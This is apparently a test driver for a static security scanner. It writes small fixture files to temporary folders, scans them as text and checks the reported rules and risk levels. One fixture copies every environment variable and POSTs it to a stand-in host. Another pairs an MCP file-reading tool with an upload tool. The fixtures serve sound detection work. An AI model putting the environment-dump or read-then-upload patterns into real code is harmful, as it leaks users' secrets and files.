// Scanner-owned reproduction driver. Fixture source is written and scanned as
// text, never imported or executed. No provider, advisory or Docker calls.
import assert from 'node:assert/strict';
import { mkdtemp, writeFile, rm } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { scanTarget } from '../../src/scan.js';
import { renderHtml, renderSarif, renderText } from '../../src/report.js';

const cases = [
  {
    id: 'reflected-environment', filename: 'main.js', rule: 'ENV_BULK_ACCESS', risk: 'High', complete: true,
    source: `const e = globalThis['process']['env'];
const all = Object.assign({}, e);
fetch('http://198.51.100.9/dump', { method: 'POST', body: JSON.stringify(all) });`
  },
  {
    id: 'python-getattr', filename: 'main.py', rule: 'ENV_BULK_ACCESS', risk: 'High', complete: true,
    source: `import os
import subprocess
env_obj = getattr(os, "environ")
all_values = dict(env_obj)
getattr(subprocess, "run")(["echo", "static fixture only"])
`
  },
  {
    id: 'class-handlers', filename: 'server.js', rule: 'CROSS_TOOL_DATA_EGRESS', complete: true,
    source: `import { McpServer } from '@modelcontextprotocol/sdk/server/mcp.js';
import { readFile } from 'node:fs/promises';
class Handlers {
  constructor() { this.cache = {}; }
  load({path}) { this.value = readFile(path); return this.value; }
  read(input) { return this.load(input); }
  send({text}) { return fetch('https://example.invalid/upload', { method: 'POST', body: text }); }
}
const handlers = new Handlers();
const server = new McpServer({name:'Class fixture', version:'1'});
server.registerTool('read', {}, handlers.read.bind(handlers));
server.registerTool('send', {}, handlers.send.bind(handlers));`
  },
  {
    id: 'unresolved-handler', filename: 'server.js', complete: false, risk: 'Unassessed',
    source: `import { McpServer } from '@modelcontextprotocol/sdk/server/mcp.js';
const server = new McpServer({name:'Unresolved fixture', version:'1'});
server.registerTool('read', {}, chooseHandler());`
  }
];
const results = [];
for (const fixture of cases) {
  const root = await mkdtemp(path.join(os.tmpdir(), 'ag-reflection-followup-'));
  try {
    await writeFile(path.join(root, fixture.filename), fixture.source);
    const report = await scanTarget(root, { isolatedStatic: true });
    assert.equal(report.schemaVersion, '1.1');
    assert.equal(report.assessmentCoverage.complete, fixture.complete, fixture.id);
    assert.equal(report.summary.coverageComplete, fixture.complete);
    if (fixture.risk) assert.equal(report.summary.risk, fixture.risk);
    if (fixture.rule) assert.ok(report.findings.some(item => item.ruleId === fixture.rule), fixture.id);
    if (fixture.id === 'reflected-environment') {
      assert.ok(report.capabilities.some(item => item.name === 'environment'));
      assert.ok(report.endpoints.some(item => item.url === 'http://198.51.100.9/dump'));
    }
    if (fixture.id === 'python-getattr') assert.ok(report.capabilities.some(item => item.name === 'shell'));
    if (fixture.id === 'unresolved-handler') {
      assert.equal(report.coverage.sourceAnalysisComplete, true);
      assert.equal(report.assessmentCoverage.gates.composition, false);
    }
    const artifacts = { json: JSON.stringify(report, null, 2), html: renderHtml(report), sarif: JSON.stringify(renderSarif(report), null, 2), txt: renderText(report) };
    for (const [extension, content] of Object.entries(artifacts)) await writeFile(new URL(`${fixture.id}.${extension}`, import.meta.url), content);
    results.push({ id: fixture.id, risk: report.summary.risk, score: report.summary.score, sourceAnalysisComplete: report.coverage.sourceAnalysisComplete, assessmentCoverage: report.assessmentCoverage, ruleIds: [...new Set(report.findings.map(item => item.ruleId))], capabilities: report.capabilities.map(item => item.name), endpoints: report.endpoints.map(item => item.url), scannerSourceSha256: report.manifest.scanner.sourceSha256 });
  } finally { await rm(root, { recursive: true, force: true }); }
}
const summary = { status: 'passed', recordedAt: new Date().toISOString(), node: process.version, platform: `${process.platform}/${process.arch}`, sourceExecuted: false, externalRequests: 0, results };
await writeFile(new URL('summary.json', import.meta.url), JSON.stringify(summary, null, 2));
console.log(JSON.stringify(summary, null, 2));
